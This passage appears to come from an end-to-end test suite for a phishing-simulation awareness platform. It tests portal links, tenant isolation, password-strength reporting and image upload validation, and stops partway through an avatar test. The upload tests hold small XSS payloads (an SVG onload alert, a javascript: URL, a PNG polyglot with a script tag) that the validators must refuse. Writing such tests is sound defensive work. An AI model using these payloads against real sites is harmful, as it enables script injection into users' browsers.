  const start = await api(`/public/portal/${portalToken2}/trainings/${assignmentId}/start`, { method: 'POST' });
  assert(start.status === 200 && start.body.path?.startsWith('/cours/'), 'starting an assignment from the portal returns a real course path');
  const courseToken = start.body.path.replace('/cours/', '');
  const courseView = await api(`/public/course/${courseToken}`);
  assert(courseView.status === 200 && courseView.body.title === `Portal course ${stamp}`, 'the minted link actually opens the right course');
  assert(Boolean(emailCourseToken) && (await api(`/public/course/${emailCourseToken}`)).status === 200, 'opening a course from the space does not cut the link of the e-mail');
  const startAgain = await api(`/public/portal/${portalToken2}/trainings/${assignmentId}/start`, { method: 'POST' });
  assert(startAgain.status === 200 && (await api(`/public/course/${emailCourseToken}`)).status === 200, 'nor does opening it a second time');
  assert((await api(`/public/portal/${portalToken2}/trainings/not-a-uuid/start`, { method: 'POST' })).status === 400, 'a malformed course id is a clean 400, not a 500');

  // --- a course can hand out a passing link directly ---
  const fromCourse = await api(`/public/course/${emailCourseToken}/portal-link`, { method: 'POST' });
  assert(fromCourse.status === 200 && fromCourse.body.path?.startsWith('/mon-espace/'), 'a course opens the space directly');
  const hopToken = fromCourse.body.path.replace('/mon-espace/', '');
  const hopView = (await api(`/public/portal/${hopToken}`)).body;
  const hopDays = (new Date(hopView.linkExpiresAt).getTime() - Date.now()) / 86_400_000;
  assert(hopDays > 6.9 && hopDays <= 7, `that link is short-lived (${hopDays.toFixed(2)} days)`);
  assert((await api(`/public/portal/${portalToken}`)).status === 200, 'and it cuts nothing');

  // --- what is written on the page matches the person's own list ---
  assert(hopView.profile.fullName === 'Portal Test' && hopView.trainings.toDo.length >= 1, 'the name on certificates is shown beforehand');
  assert(!('trainingId' in hopView.nextBestAction), 'the page no longer offers a training presented as tied to a skill');

  // --- preferences, saved one by one ---
  const recapOff = await api(`/public/portal/${portalToken}/profile/recap`, { method: 'PUT', body: JSON.stringify({ subscribed: false }) });
  assert(recapOff.status === 200 && (await api(`/public/portal/${portalToken}`)).body.profile.recapSubscribed === false, 'the monthly recap can be turned off from the space');
  await api(`/public/portal/${portalToken}/profile/recap`, { method: 'PUT', body: JSON.stringify({ subscribed: true }) });

  // --- lost link: the same answer whatever the address ---
  const known = await api('/public/portal/request-link', { method: 'POST', body: JSON.stringify({ email: `portal-${stamp}@example.com` }) });
  const unknown = await api('/public/portal/request-link', { method: 'POST', body: JSON.stringify({ email: `nobody-${stamp}@example.com` }) });
  assert(known.status === 200 && unknown.status === 200 && JSON.stringify(known.body) === JSON.stringify(unknown.body), 'asking for a link says nothing about whether the address is known');
  assert((await api('/public/portal/request-link', { method: 'POST', body: JSON.stringify({ email: 'not-an-address' }) })).status === 400, 'an invalid address is refused');

  // --- revocation: by the person (the page in use stays), then by an administrator (everything stops) ---
  const revokedOthers = await api(`/public/portal/${portalToken2}/revoke-other-links`, { method: 'POST' });
  assert(revokedOthers.status === 200 && revokedOthers.body.revoked >= 2, 'the person can cut their other links');
  assert((await api(`/public/portal/${portalToken}`)).status === 410 && (await api(`/public/portal/${hopToken}`)).status === 410, 'those links stop at once');
  assert((await api(`/public/portal/${portalToken2}`)).status === 200, 'the one in use keeps working');
  assert((await api(`/employees/${employee.id}/portal-links/revoke`, { method: 'POST' }, orgB.accessToken)).status === 404, 'another organisation cannot cut them');
  const revokedAll = await api(`/employees/${employee.id}/portal-links/revoke`, { method: 'POST' }, orgA.accessToken);
  assert(revokedAll.status === 200 && revokedAll.body.revoked >= 1 && (await api(`/public/portal/${portalToken2}`)).status === 410, 'an administrator can cut all of them');
  const reissued = (await api(`/public/league/${leagueToken}/portal-link`, { method: 'POST' })).body;
  const portalToken3 = reissued._devPath?.replace('/mon-espace/', '');
  assert(Boolean(portalToken3) && (await api(`/public/portal/${portalToken3}`)).status === 200, 'a new link can still be sent afterwards');

  // --- the rate limit counts once, and per link ---
  const counted = await fetch(`${API_URL}/public/portal/${portalToken3}`);
  const left = Number(counted.headers.get('x-ratelimit-remaining'));
  assert(left < 30 && (await fetch(`${API_URL}/public/portal/${portalToken3}`)).headers.get('x-ratelimit-remaining') === String(left - 1), 'one request counts once against the limit');
  const otherLink = await fetch(`${API_URL}/public/portal/rate-limit-${stamp}`);
  assert(Number(otherLink.headers.get('x-ratelimit-remaining')) === 29, 'another link from the same address has its own budget');

  // --- IDOR / tenant isolation ---
  const { body: employeeB } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `portal-b-${stamp}@example.com`, firstName: 'Portal', lastName: 'B' }) }, orgB.accessToken);
  const { body: scenariosB } = await api('/scenarios', {}, orgB.accessToken);
  const { body: campaignB } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Portal B ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenariosB[0].id, employeeIds: [employeeB.id] }) }, orgB.accessToken);
  const { body: launchB } = await api(`/campaigns/${campaignB.id}/launch`, { method: 'POST' }, orgB.accessToken);
  const { body: rosterB } = await api(`/campaigns/${campaignB.id}/report/recipients`, {}, orgB.accessToken);
  const recipientIdB = rosterB.items.find((r) => r.employeeId === employeeB.id)?.recipientId;
  const leagueTokenB = launchB._devTrackingUrls.find((u) => u.recipientId === recipientIdB).trackingUrl.split('/t/')[1];
  const fromLeagueB = await api(`/public/league/${leagueTokenB}/portal-link`, { method: 'POST' });
  const portalTokenB = fromLeagueB.body._devPath.replace('/mon-espace/', '');

  const dashB = (await api(`/public/portal/${portalTokenB}`)).body;
  assert(!JSON.stringify(dashB).includes(assignmentId), "org B's own 'Mon espace' never mentions org A's assignment");
  const crossStart = await api(`/public/portal/${portalTokenB}/trainings/${assignmentId}/start`, { method: 'POST' });
  assert(crossStart.status === 404, "org B's portal token cannot start org A's assignment by id (got " + crossStart.status + ')');
  const crossView = await api(`/public/portal/${portalToken3}`);
  assert(crossView.status === 200 && !JSON.stringify(crossView.body).includes(employeeB.id), "org A's own portal never leaks into org B's, and vice versa (checked both directions)");
}

async function testPasswordHealth(orgA, orgB) {
  console.log('\nPassword Health: no password endpoint, strict events, flags, aggregate-only insights, isolation');
  const A = orgA.accessToken;
  const B = orgB.accessToken;

  // --- the server never analyses a password: there is no such route, and a password in any event is refused ---
  for (const path of ['/password-health/check', '/password-health/analyze', '/password-health']) {
    const r = await api(path, { method: 'POST', body: JSON.stringify({ password: 'hunter2-not-sent' }) }, A);
    assert(r.status === 404, `there is no ${path} endpoint that could receive a password (got ${r.status})`);
  }
  const withPassword = await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_opened', password: 'hunter2-not-sent' }) }, A);
  assert(withPassword.status === 400, 'an event carrying a "password" field is rejected outright (forbidNonWhitelisted)');
  for (const extra of [{ hash: 'ABCDE' }, { hashPrefix: '5BAA6' }, { length: 12 }, { userId: 'x' }, { organizationId: 'x' }]) {
    const r = await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_opened', ...extra }) }, A);
    assert(r.status === 400, `an event carrying ${Object.keys(extra)[0]} is rejected`);
  }
  const badType = await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_typed' }) }, A);
  const badLevel = await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_analysis_completed', strengthLevel: 'hunter2', exposure: 'FOUND' }) }, A);
  assert(badType.status === 400 && badLevel.status === 400, 'free text is impossible: type / strength / exposure are closed vocabularies');
  assert((await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_opened' }) })).status === 401, 'events require authentication');

  // --- config + flags (per organisation, from the session) ---
  const cfg = await api('/password-health/config', {}, A);
  assert(cfg.body.enabled === true && cfg.body.hibpEnabled === true, 'default config: enabled with the Pwned Passwords check');
  const off = await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ hibpEnabled: false, password: 'x', apiKey: 'k' }) }, A);
  assert(off.body.hibpEnabled === false && !('apiKey' in off.body) && !('password' in off.body), 'settings are sanitised (unknown keys dropped) and can switch the HIBP check off');
  assert((await api('/password-health/config', {}, A)).body.hibpEnabled === false, 'the browser sees the flag');
  assert((await api('/password-health/config', {}, B)).body.hibpEnabled === true, 'organisation A\'s flag does not leak into organisation B');
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ enabled: false }) }, A);
  assert((await api('/password-health/config', {}, A)).body.hibpEnabled === false && (await api('/password-health/config', {}, A)).body.enabled === false, 'master switch off disables everything');
  await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_analysis_completed', strengthLevel: 'WEAK', exposure: 'FOUND' }) }, A);
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ enabled: true, hibpEnabled: true }) }, A);

  // --- aggregate-only insights, hidden below the minimum, isolated per organisation ---
  const early = (await api('/password-health/insights', {}, B)).body;
  assert(early.available === false, 'insights are hidden below the minimum number of analyses');
  for (let i = 0; i < 6; i += 1) await api('/password-health/events', { method: 'POST', body: JSON.stringify({ type: 'password_health_analysis_completed', strengthLevel: i % 2 ? 'WEAK' : 'STRONG', exposure: i === 0 ? 'FOUND' : 'NOT_FOUND' }) }, B);
  const insightsB = (await api('/password-health/insights', {}, B)).body;
  assert(insightsB.available === true && insightsB.completed === 6 && insightsB.exposedPercent === 17, `organisation B sees its own aggregate (got ${JSON.stringify(insightsB).slice(0, 120)})`);
  assert(!/userId|employee|email|password|hash/i.test(JSON.stringify(insightsB)), 'insights carry no person, password or hash');
  const insightsA = (await api('/password-health/insights', {}, A)).body;
  assert(insightsA.available === false, 'organisation B\'s analyses never appear in organisation A\'s insights');
  assert((await api('/password-health/insights')).status === 401, 'insights require authentication');
}

async function testCampaignPasswordStrength(orgA, orgB) {
  console.log('\nCampaign password-strength: opt-in, script only when needed, level-only endpoint, anonymous aggregate');
  const stamp = Date.now();
  const A = orgA.accessToken;
  // The public routes live at the server root (not under /api/v1).
  const post = async (path, body) => { const r = await fetch(`${PUBLIC_URL}${path}`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) }); return { status: r.status }; };
  const waitFor = async (fn, attempts = 30) => { for (let i = 0; i < attempts; i += 1) { const v = await fn(); if (v) return v; await new Promise((r) => setTimeout(r, 1000)); } return null; };
  const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `cps-${label}-${stamp}@example.com`, firstName: `Cps${label}`, lastName: 'Test' }) }, A)).body;
  const withField = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `CPS login ${stamp}`, category: 'Général', contentType: 'HTML', body: '<h1>Connexion</h1><input type="text" placeholder="Email"><input type="password" placeholder="Mot de passe"><button type="button">Se connecter</button>' }) }, A)).body;
  const noField = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `CPS info ${stamp}`, category: 'Général', contentType: 'HTML', body: '<h1>Information</h1><p>Rien à saisir</p>' }) }, A)).body;
  const { body: scenarios } = await api('/scenarios', {}, A);
  const scenario = scenarios.find((s) => s.category === 'Microsoft 365') ?? scenarios[0];
  const launchCampaign = async (label, page, people) => {
    const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `CPS ${label} ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenario.id, landingPageTemplateId: page.id, employeeIds: people.map((p) => p.id) }) }, A);
    const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, A);
    await waitFor(async () => (await api(`/campaigns/${campaign.id}/report`, {}, A)).body.kpis.sent >= people.length);
    // Tokens are matched to people through the recipient list, never through array order.
    const { body: roster } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, A);
    const recipientIds = people.map((p) => roster.items.find((r) => r.employeeId === p.id)?.recipientId);
    const tokens = recipientIds.map((id) => launch._devTrackingUrls.find((u) => u.recipientId === id).trackingUrl.split('/t/')[1]);
    return { campaign, tokens, recipientIds };
  };

  // --- OFF by default: the page is served exactly as before (no script, no script-src) ---
  const settings = (await api('/settings/password-health', {}, A)).body;
  assert(settings.campaignStrengthEnabled === false, 'the campaign measurement is OFF by default (opt-in)');
  const people = [];
  for (const label of ['a', 'b', 'c', 'd', 'e', 'f']) people.push(await mk(label));
  const first = await launchCampaign('main', withField, people);
  const offRes = await fetch(`${PUBLIC_URL}/p/${first.tokens[0]}`);
  const offHtml = await offRes.text();
  assert(!/<script/i.test(offHtml) && !/script-src/.test(offRes.headers.get('content-security-policy') ?? ''), 'OFF: no script in the page and no script-src in its CSP');
  const offPost = await post(`/p/${first.tokens[0]}/strength`, { level: 'WEAK' });
  assert(offPost.status === 204, 'OFF: the endpoint answers 204 without revealing anything');

  // --- ON: our own fixed script is added, only on pages that really have a password field ---
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthEnabled: true }) }, A);
  const onRes = await fetch(`${PUBLIC_URL}/p/${first.tokens[1]}`);
  const onHtml = await onRes.text();
  const csp = onRes.headers.get('content-security-policy') ?? '';
  const scripts = onHtml.match(/<script\b[^>]*>/gi) ?? [];
  assert(scripts.length === 1 && /src="[^"]*\/p\/_assets\/landing-strength\.js\?v=[0-9a-f]{16}"/.test(scripts[0]) && new RegExp(`data-endpoint="[^"]*/p/${first.tokens[1]}/strength"`).test(scripts[0]), 'ON: exactly one script tag, ours, pointing at the versioned asset and this recipient\'s strength endpoint');
  assert(/script-src http[^;]*3001/.test(csp) && /connect-src http[^;]*3001/.test(csp) && !/'unsafe-inline'[^;]*script|script-src[^;]*unsafe/.test(csp) && /default-src 'none'/.test(csp), 'ON: the CSP allows scripts and connections only from the API origin (no unsafe-inline / eval)');
  assert(!/<input[^>]*\sname=/i.test(onHtml) && /type="password"/.test(onHtml), 'ON: the fields still carry no name (nothing is ever serialised)');
  const noFieldRes = await fetch(`${PUBLIC_URL}/p/${(await launchCampaign('nofield', noField, [people[0]])).tokens[0]}`);
  assert(!/<script/i.test(await noFieldRes.text()) && !/script-src/.test(noFieldRes.headers.get('content-security-policy') ?? ''), 'ON: a page WITHOUT a password field gets no script and keeps the strict CSP');

  const asset = await fetch(`${PUBLIC_URL}/p/_assets/landing-strength.js`);
  const js = await asset.text();
  assert(asset.status === 200 && /javascript/.test(asset.headers.get('content-type') ?? '') && js.length > 10000 && !/localStorage|sessionStorage|document\.cookie/.test(js), 'the script is served as JavaScript and cannot persist anything');

  // --- the endpoint accepts ONE level and nothing else ---
  const tok = first.tokens;
  for (const extra of [{ password: 'hunter2-not-sent' }, { hash: 'ABCDE' }, { length: 8 }, { value: 'x' }]) {
    const r = await post(`/p/${tok[1]}/strength`, { level: 'WEAK', ...extra });
    assert(r.status === 400, `a body carrying ${Object.keys(extra)[0]} is rejected (400)`);
  }
  assert((await post(`/p/${tok[1]}/strength`, { level: 'hunter2' })).status === 400, 'a level outside the five is rejected');
  assert((await post('/p/not-a-real-token/strength', { level: 'WEAK' })).status === 204, 'an unknown token gets the same 204 (no oracle)');

  // --- below the minimum, nothing is shown; then an anonymous aggregate, counted once per person ---
  const report = async () => (await api(`/campaigns/${first.campaign.id}/report/password-strength`, {}, A)).body;
  const levels = ['VERY_WEAK', 'WEAK', 'WEAK', 'STRONG', 'VERY_STRONG'];
  for (let i = 0; i < 4; i += 1) await post(`/p/${tok[i]}/strength`, { level: levels[i] });
  const early = await report();
  assert(early.enabled === true && early.available === false && early.measured === 4, 'below 5 measurements the distribution is hidden (it could single someone out)');
  await post(`/p/${tok[4]}/strength`, { level: levels[4] });
  await post(`/p/${tok[4]}/strength`, { level: 'VERY_WEAK' });
  await post(`/p/${tok[0]}/strength`, { level: 'VERY_STRONG' });
  const agg = await report();
  assert(agg.available === true && agg.measured === 5, `each person is counted once (replays ignored), got ${agg.measured}`);
  assert(agg.weakPercent === 60 && agg.strongPercent === 40, `the aggregate matches what was reported (got weak ${agg.weakPercent} / strong ${agg.strongPercent})`);
  assert(!/employee|recipient|email|token|password|hash/i.test(JSON.stringify(agg)), 'the aggregate carries no person, token, password or hash');

  // --- isolation, switch-off, RBAC ---
  assert((await api(`/campaigns/${first.campaign.id}/report/password-strength`, {}, orgB.accessToken)).status === 404, 'organisation B cannot read organisation A\'s campaign aggregate');
  assert((await api(`/campaigns/${first.campaign.id}/report/password-strength`)).status === 401, 'the aggregate requires authentication');
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthEnabled: false }) }, A);
  await post(`/p/${tok[5]}/strength`, { level: 'WEAK' });
  const off = await report();
  assert(off.enabled === false, 'switched off: the report reflects it');
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthEnabled: true }) }, A);
  assert((await report()).measured === 5, 'measurements sent while the option was off were ignored');

  // --- anonymous mode never attaches a level to a person ---
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthEnabled: true }) }, A);
  const rows = async (campaignId) => (await api(`/campaigns/${campaignId}/report/recipients?pageSize=100`, {}, A)).body.items;
  assert((await rows(first.campaign.id)).every((r) => !r.passwordStrength), 'anonymous mode: no strength level is attached to any recipient');

  // --- identified mode: the level (never the value) is attached to the person who typed it ---
  assert((await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthIdentified: true }) }, A)).body.campaignStrengthIdentified === true, 'identified mode is a separate, explicit opt-in');
  const pair = [await mk('x'), await mk('y')];
  const second = await launchCampaign('identified', withField, pair);
  await post(`/p/${second.tokens[0]}/strength`, { level: 'VERY_WEAK' });
  await post(`/p/${second.tokens[1]}/strength`, { level: 'VERY_STRONG' });
  const identified = await rows(second.campaign.id);
  const byName = (n) => identified.find((r) => r.name.startsWith(n));
  assert(byName('Cpsx')?.passwordStrength === 'VERY_WEAK' && byName('Cpsy')?.passwordStrength === 'VERY_STRONG', 'identified mode: the report says which person has which level');
  assert(!/hunter|password"|hash/i.test(JSON.stringify(identified.map((r) => r.passwordStrength))), 'only a level is ever attached (no value, no hash)');
  const csv = await (await fetch(`${API_URL}/campaigns/${second.campaign.id}/report/export.csv`, { headers: { Authorization: `Bearer ${A}` } })).text();
  assert(/Robustesse du mot de passe saisi/.test(csv) && /Cpsx[^\n]*VERY_WEAK/.test(csv), 'the CSV export carries the level too');
  const identifiedReport = (await api(`/campaigns/${second.campaign.id}/report/password-strength`, {}, A)).body;
  assert(identifiedReport.identified === true && identifiedReport.available === true && identifiedReport.measured === 2, 'identified mode: the result shows from the first measurement (no anonymity threshold: people are named)');
  const empLevels = (await api('/password-health/employees', {}, A)).body.levels;
  assert(empLevels[pair[0].id] === 'VERY_WEAK' && empLevels[pair[1].id] === 'VERY_STRONG', 'the Employees list can show each person\'s latest level next to their name');
  assert(Object.keys((await api('/password-health/employees', {}, orgB.accessToken)).body.levels).length === 0, 'organisation B sees no level of organisation A\'s people');
  assert((await api('/campaigns/' + second.campaign.id + '/report/recipients', {}, orgB.accessToken)).status === 404, 'organisation B cannot read who has which level');
  assert((await api(`/campaigns/${second.campaign.id}/report/recipients`)).status === 401, 'the per-person view requires authentication');

  // --- erasure and switching the mode off remove the personal link ---
  await api(`/employees/${pair[0].id}/erase`, { method: 'POST' }, A);
  assert((await rows(second.campaign.id)).find((r) => r.recipientId === second.recipientIds[0])?.passwordStrength === null, 'erasing an employee clears the level attached to them');
  assert((await api('/password-health/employees', {}, A)).body.levels[pair[0].id] === undefined, 'an erased employee no longer has a level in the list');
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthIdentified: false }) }, A);
  assert((await rows(second.campaign.id)).every((r) => !r.passwordStrength) && Object.keys((await api('/password-health/employees', {}, A)).body.levels).length === 0, 'leaving identified mode erases every level attached to people');
  await api('/settings/password-health', { method: 'PUT', body: JSON.stringify({ campaignStrengthEnabled: false }) }, A);
}

async function testGroupsWorkflow(orgA, orgB) {
  console.log('\nGroups: create with members in one step, rename, empty-group filter, isolation');
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const stamp = Date.now();
  const mk = async (label, token = A) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `grp-${label}-${stamp}@example.com`, firstName: `Grp${label}`, lastName: 'Test' }) }, token)).body;
  const [p1, p2, p3] = [await mk('a'), await mk('b'), await mk('c')];
  const foreign = await mk('f', B);

  const created = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `  Finance ${stamp}  `, employeeIds: [p1.id, p2.id, foreign.id, '00000000-0000-0000-0000-000000000000'] }) }, A);
  assert(created.status === 201 && created.body.name === `Finance ${stamp}` && created.body.memberCount === 2, `a group is created WITH its first members in one call, name trimmed, foreign/unknown ids ignored (got ${created.status} / ${created.body.memberCount})`);
  const groupId = created.body.id;
  const members = (await api(`/employees?groupId=${groupId}&page=1&limit=50`, {}, A)).body;
  assert(members.total === 2 && members.items.every((m) => [p1.id, p2.id].includes(m.id)), 'the members list of a group returns exactly those people');
  assert((await api('/groups', {}, A)).body.find((g) => g.id === groupId)?.memberCount === 2, 'the group list carries the member count');
  assert((await api(`/employees/${foreign.id}`, {}, B)).body.groups.length === 0, 'a person of another organisation was NOT added');

  const dup = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `FINANCE ${stamp}` }) }, A);
  assert(dup.status === 409, 'group names are unique regardless of case (409)');
  assert((await api('/groups', { method: 'POST', body: JSON.stringify({ name: '   ' }) }, A)).status === 400, 'an empty name is refused');
  assert((await api('/groups', { method: 'POST', body: JSON.stringify({ name: `X ${stamp}`, isAdmin: true }) }, A)).status === 400, 'unknown fields are refused');

  const renamed = await api(`/groups/${groupId}`, { method: 'PATCH', body: JSON.stringify({ name: `Finance & Compta ${stamp}` }) }, A);
  assert(renamed.status === 200 && renamed.body.name === `Finance & Compta ${stamp}`, 'a group can be renamed');
  const other = (await api('/groups', { method: 'POST', body: JSON.stringify({ name: `RH ${stamp}` }) }, A)).body;
  assert((await api(`/groups/${other.id}`, { method: 'PATCH', body: JSON.stringify({ name: `Finance & Compta ${stamp}` }) }, A)).status === 409, 'renaming onto an existing name is refused');
  assert((await api(`/groups/${groupId}`, { method: 'PATCH', body: JSON.stringify({ name: `Finance & Compta ${stamp}` }) }, A)).status === 200, 'keeping its own name is not a conflict');
  assert((await api(`/groups/${groupId}`, { method: 'PATCH', body: JSON.stringify({ name: 'Piraté' }) }, B)).status === 404, 'organisation B cannot rename organisation A\'s group');

  // add / remove members through the existing bulk endpoint, which the group page uses
  await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [p3.id], addGroupIds: [groupId] }) }, A);
  assert((await api(`/employees?groupId=${groupId}&page=1&limit=50`, {}, A)).body.total === 3, 'adding a member is reflected');
  await api('/employees/bulk/groups', { method: 'POST', body: JSON.stringify({ employeeIds: [p1.id, p2.id], removeGroupIds: [groupId] }) }, A);
  assert((await api(`/employees?groupId=${groupId}&page=1&limit=50`, {}, A)).body.total === 1, 'removing members is reflected');

  // "Sans groupe": people nobody has placed yet
  const none = (await api('/employees?groupId=none&page=1&limit=200', {}, A)).body;
  assert(none.items.some((e) => e.id === p1.id) && !none.items.some((e) => e.id === p3.id), '"Sans groupe" lists people with no group and not the grouped ones');
  assert((await api('/employees/ids?groupId=none', {}, A)).body.ids.includes(p2.id), 'the ids endpoint understands "Sans groupe" too (select all results)');
  assert((await api('/employees?groupId=none&page=1&limit=200', {}, B)).body.items.every((e) => e.email.includes('@example.com')) && !(await api('/employees?groupId=none&page=1&limit=200', {}, B)).body.items.some((e) => [p1.id, p2.id].includes(e.id)), 'the "Sans groupe" filter never crosses organisations');
  assert((await api(`/groups/${groupId}`, { method: 'DELETE' }, B)).status === 404, 'organisation B cannot delete organisation A\'s group');
  await api(`/groups/${groupId}`, { method: 'DELETE' }, A);
  await api(`/groups/${other.id}`, { method: 'DELETE' }, A);
  assert(!(await api('/groups', {}, A)).body.some((g) => g.id === groupId), 'a deleted group disappears');
}

async function testOrganizationLogo(orgA, orgB) {
  console.log('\nOrganisation logo: manage permission only, validated raster images, visible to every member, isolated');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  // A real 1×1 PNG.
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';

  assert((await api('/organizations/me', {}, A)).body.logoUrl === null, 'by default an organisation has no logo (initials are shown)');
  assert((await api('/organizations/me/logo', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG }) })).status === 401, 'setting a logo requires authentication');

  // --- validation ---
  const bad = async (dataUrl, why) => assert((await api('/organizations/me/logo', { method: 'PUT', body: JSON.stringify({ dataUrl }) }, A)).status === 400, why);
  await bad(`data:image/svg+xml;base64,${Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>').toString('base64')}`, 'an SVG is refused (script / external references)');
  await bad('data:image/png;base64,' + Buffer.from('this is not a png').toString('base64'), 'a file whose bytes are not the declared format is refused');
  await bad('https://evil.example/logo.png', 'a remote URL is refused (nothing is fetched or hot-linked)');
  await bad('javascript:alert(1)', 'a javascript: URL is refused');
  await bad('data:image/png;base64,' + 'A'.repeat(140_000), 'an oversized image is refused');
  assert((await api('/organizations/me/logo', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG, organizationId: orgB.user.tenantId }) }, A)).status === 400, 'no other field is accepted (the organisation always comes from the session)');
  assert((await api('/organizations/me', {}, A)).body.logoUrl === null, 'nothing was stored by the refused attempts');

  // --- an owner can set it; every member sees it ---
  const set = await api('/organizations/me/logo', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG }) }, A);
  assert(set.status === 200 && /^\/public\/branding\/[0-9a-f-]+\/logo\?v=[0-9a-f]{12}$/.test(set.body.logoUrl ?? ''), 'a member allowed to manage settings can set the logo (answered as a cacheable URL, never the image itself)');
  const served = await fetch(`${API_URL}${set.body.logoUrl}`);
  assert(served.status === 200 && served.headers.get('content-type') === 'image/png' && Buffer.from(await served.arrayBuffer()).equals(Buffer.from(PNG.split(',')[1], 'base64')), 'the logo URL serves exactly the stored image');
  const logoUrl = set.body.logoUrl;
  assert((await api('/organizations/me', {}, A)).body.logoUrl === logoUrl, 'the logo is returned with the current organisation');
  assert((await api('/organizations/mine', {}, A)).body.find((o) => o.id === orgA.user.tenantId)?.logoUrl === logoUrl, 'and in the list used by the organisation switcher');

  const email = `logo-analyst-${stamp}@example.com`;
  const created = await createMember({ firstName: 'Ana', lastName: 'Logo', email, password: 'Password123!', role: 'ANALYST' }, A);
  assert(created.status === 201 || created.status === 200, `an analyst account was created in the organisation (got ${created.status})`);
  const analyst = await login(email, 'Password123!');
  assert((await api('/organizations/me', {}, analyst.accessToken)).body.logoUrl === logoUrl, 'a member WITHOUT the settings permission sees the logo too');
  assert((await api('/organizations/mine', {}, analyst.accessToken)).body.some((o) => o.logoUrl === logoUrl), 'including in their organisation list');
  assert((await api('/organizations/me/logo', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG }) }, analyst.accessToken)).status === 403, 'but cannot change it (403)');
  assert((await api('/organizations/me/logo', { method: 'DELETE' }, analyst.accessToken)).status === 403, 'nor remove it (403)');
  assert((await api('/organizations/me', {}, analyst.accessToken)).body.logoUrl === logoUrl, 'the logo is unchanged after those attempts');

  // --- isolation ---
  assert((await api('/organizations/me', {}, B)).body.logoUrl === null, 'organisation B does not get organisation A\'s logo');
  assert((await api('/organizations/mine', {}, B)).body.every((o) => o.logoUrl !== logoUrl), 'nor in its switcher list');

  // --- removal goes back to initials ---
  const del = await api('/organizations/me/logo', { method: 'DELETE' }, A);
  assert(del.status === 200 && (await api('/organizations/me', {}, A)).body.logoUrl === null, 'the logo can be removed (back to the initials)');
}

async function testMyAvatar(orgA, orgB) {
  console.log('\nPersonal avatar: validated, re-encoded on the server, own account only, in /me (not in the session), back to initials on removal');
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  // A real 1×1 PNG.
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';

  assert((await api('/me', {}, A)).body.avatarDataUrl === null, 'by default an account has no avatar (initials are shown)');
  assert((await api('/me/avatar', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG }) })).status === 401, 'setting an avatar requires authentication');

  // --- validation: same discipline as the organisation logo (common/small-image.ts) ---
  const bad = async (dataUrl, why) => assert((await api('/me/avatar', { method: 'PUT', body: JSON.stringify({ dataUrl }) }, A)).status === 400, why);
  await bad(`data:image/svg+xml;base64,${Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>').toString('base64')}`, 'an SVG is refused (script / external references)');
  await bad('data:image/png;base64,' + Buffer.from('this is not a png').toString('base64'), 'a file whose bytes are not the declared format is refused');
  await bad('https://evil.example/avatar.png', 'a remote URL is refused (nothing is fetched or hot-linked)');
  await bad('javascript:alert(1)', 'a javascript: URL is refused');
  await bad('data:image/png;base64,' + 'A'.repeat(140_000), 'an oversized image is refused');
  // A PNG signature followed by something else: its first bytes pass the format check, but it does not DECODE as a PNG.
  await bad('data:image/png;base64,' + Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.from('<html><script>alert(1)</script></html>')]).toString('base64'), 'a file that only starts like a PNG is refused once decoded (the photo is re-encoded, never stored as sent)');
  assert((await api('/me/avatar', { method: 'PUT', body: JSON.stringify({ dataUrl: PNG, userId: orgB.user.id }) }, A)).status === 400, 'no other field is accepted (the account always comes from the session, never a body field)');
  assert((await api('/me', {}, A)).body.avatarDataUrl === null, 'nothing was stored by the refused attempts');

  // --- anyone signed in may set their OWN avatar (no organization.settings.manage needed — it is a personal setting) ---
  // A real PNG with something appended after its end: accepted as an image, but what was appended never reaches storage.
  const tail = '<html><script>alert(1)</script></html>';
